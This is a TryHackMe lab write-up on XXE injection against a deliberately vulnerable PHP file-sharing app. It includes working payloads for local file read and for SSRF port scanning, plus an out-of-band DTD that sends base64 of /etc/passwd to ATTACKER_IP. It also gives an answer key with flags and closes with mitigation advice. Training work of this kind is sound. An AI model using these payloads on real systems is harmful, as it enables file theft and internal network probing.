# TryHackMe WEB1 — Injection Module
## Room 4: XXE Injection

| | |
|---|---|
| **Platform** | TryHackMe |
| **Path** | Web Application Pentester Level 1 (WEB1) |
| **Module** | Injection Attacks |
| **Difficulty** | Medium |
| **Target app** | EasyShare (file-sharing app, PHP) |
| **Parser** | PHP `DOMDocument` with external entities enabled |
| **Goal** | Exploit XML External Entity injection for file read, SSRF, and out-of-band exfiltration |

---

## Task 1–3 — Concepts

| Question | Answer |
|---|---|
| XML grew out of which markup language? | **SGML** (Standard Generalized Markup Language) |
| The grammar defining an XML document's allowed structure | **DTD** (Document Type Definition) |
| Parser that builds the whole document into a memory tree with random node access | **DOM Parser** |

**Core concept:** a DTD can declare **entities**; an **external entity** points at a URL/file (`SYSTEM "file:///..."`) and the parser dereferences it. If the parser has entity expansion enabled, attacker-controlled XML can make the server read files, make HTTP requests, or exfiltrate data.

---

## Task 4 — In-Band XXE: File Read

The contact form posts XML to `contact_submit.php`. Vulnerable code:

```php
libxml_disable_entity_loader(false);
$xmlData = file_get_contents('php://input');
$doc = new DOMDocument();
$doc->loadXML($xmlData, LIBXML_NOENT | LIBXML_DTDLOAD);
$expandedContent = $doc->getElementsByTagName('name')[0]->textContent;
echo "Thank you, " . $expandedContent . "! Your message has been received.";
```

`LIBXML_NOENT` expands entities and the `<name>` value is **reflected** → in-band XXE.

### Step 1 — control test (prove the primitive)

```bash
curl -s -X POST http://$T/contact_submit.php -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY> <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<contact><name>&xxe;</name><email>a@a.c</email><subject>s</subject><message>m</message></contact>'
```

The response echoes the server's hostname → file read works.

### Step 2 — read the flag file

Swap the entity target for the flag file in `/opt`:

```xml
<!ENTITY xxe SYSTEM "file:///opt/14232d6db2b5fd937aa92e8b3c48d958.txt">
```

**Answer:** file contents → **`THM{1N_b4Nd_1$_34sYY}`**

### ⚠️ Trap: blank output ≠ missing file

`file://` returns empty when the file contains `<`, `>`, or `&` (entity expansion breaks the XML parse). For source/config files use the PHP filter and decode base64:

```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/contact_submit.php">
```

---

## Task 5 — Out-of-Band XXE (Exfiltration)

When nothing is reflected, exfiltrate via a side channel: an **attacker-hosted DTD** with parameter entities.

### Attacker box: `sample.dtd`

```xml
<!ENTITY % cmd SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY exfil SYSTEM 'http://ATTACKER_IP:1337/?data=%cmd;'>">
%oob;
```

### Victim request

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://ATTACKER_IP/sample.dtd">
  %dtd;
]>
<contact><name>x</name><email>a@a.c</email><subject>s</subject><message>m</message></contact>
```

The base64 of the file arrives in your web server's access log (query string).

**Answer:** technique name → **Out-of-Band XXE** (demonstration task, no separate flag)

---

## Task 6 — SSRF Through the XML Parser

An external entity can be an **HTTP URL** — the server fetches it for you → Server-Side Request Forgery.

```xml
<!ENTITY xxe SYSTEM "http://localhost:81/">
```

Reference `&xxe;` inside `<name>` and the internal service's response is reflected in-band → the XXE primitive doubles as an **internal port scanner**.

```bash
for P in 79 80 81 82 83; do
  # same request, vary only the entity target http://localhost:$P/
done
```

Only one port answers with content.

**Answers:**
- Internal application port → **81**
- Flag on the internal landing page → **`THM{0O8_xx3!!}`**

---

## Task 7–8 — Mitigation & Conclusion

**Fix:** make the parser refuse external entities.

```php
libxml_disable_entity_loader(true);   // or modern libxml with entity loading off by default
// NEVER pass LIBXML_NOENT | LIBXML_DTDLOAD
```

More broadly:
- **Disable DTDs** and external entity resolution entirely.
- Prefer a hardened parser configuration over filtering payloads.
- Treat every XML input (SOAP, SAML, SVG, `.docx`/`.xlsx` uploads, `application/xml` APIs) as a potential XXE sink.

---

## Answers Summary

| # | Question | Answer |
|---|---|---|
| 1 | Markup language XML derived from | SGML |
| 2 | Grammar defining XML structure | DTD |
| 3 | Memory-tree parser with random access | DOM Parser |
| 4 | Flag file in `/opt` (in-band read) | THM{1N_b4Nd_1$_34sYY} |
| 5 | Blind exfiltration technique | Out-of-Band XXE |
| 6 | Internal application port | 81 |
| 7 | Internal service flag | THM{0O8_xx3!!} |

---

## Payload Cheat Sheet

| Purpose | Payload |
|---|---|
| File read | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| Base64 read (avoids parse errors) | `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">` |
| SSRF | `<!ENTITY xxe SYSTEM "http://localhost:PORT/">` |
| OOB exfiltration | external DTD with `%cmd` + `%oob` parameter entities |
| Directory listing (PHP) | `<!ENTITY xxe SYSTEM "php://filter/...">` or `file:///` on directories |

---

## Key Takeaways

1. **Any XML sink is three bugs, not one** — the same external-entity primitive gives you file read, SSRF, and out-of-band exfiltration.
2. **A blind primitive is not a dead primitive** — an empty reflection usually means the parse broke on markup, not that the file is missing. Keep a control file to tell them apart.
3. **`php://filter` base64** is the fix for reading anything containing `<`, `>`, `&`.
4. **SSRF via XXE** can reach localhost-only services that are never exposed to you directly.
5. **Mitigation is configuration, not filtering** — disable DTDs/external entities at the parser level.
